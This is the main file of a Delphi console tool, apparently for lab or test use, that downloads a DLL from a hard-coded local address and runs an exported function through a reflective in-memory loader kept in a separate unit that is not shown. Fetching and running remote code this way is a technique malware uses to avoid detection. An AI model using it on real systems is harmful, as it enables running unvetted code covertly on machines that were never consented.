program RunRemoteDll;

{$APPTYPE CONSOLE}

{$R *.res}

uses
  System.SysUtils,
  ReflectiveLoader in 'ReflectiveLoader.pas';

var
  URL: string;
  ExportedFunction: string;
  Result: string;

begin
  try
    // Configure these parameters
    URL := 'http://192.168.10.31/TestDll.dll';
    ExportedFunction := 'MyExportedFunction';

    WriteLn('=============================================================');
    WriteLn(' Delphi Reflective DLL Loader');
    WriteLn('=============================================================');
    WriteLn;
    WriteLn('[*] URL: ' + URL);
    WriteLn('[*] Exported Function: ' + ExportedFunction);
    WriteLn;
    WriteLn('Press ENTER to start loading...');
    ReadLn;

    // Load and execute the remote DLL
    Result := LoadRemoteDLL(URL, ExportedFunction);

    WriteLn;
    WriteLn('=============================================================');
    WriteLn(' Results');
    WriteLn('=============================================================');
    WriteLn(Result);
    WriteLn;
    WriteLn('=============================================================');
    WriteLn;
    WriteLn('Press ENTER to exit...');
    ReadLn;
  except
    on E: Exception do
    begin
      WriteLn('[-] Exception: ' + E.ClassName + ': ' + E.Message);
      ReadLn;
    end;
  end;
end.

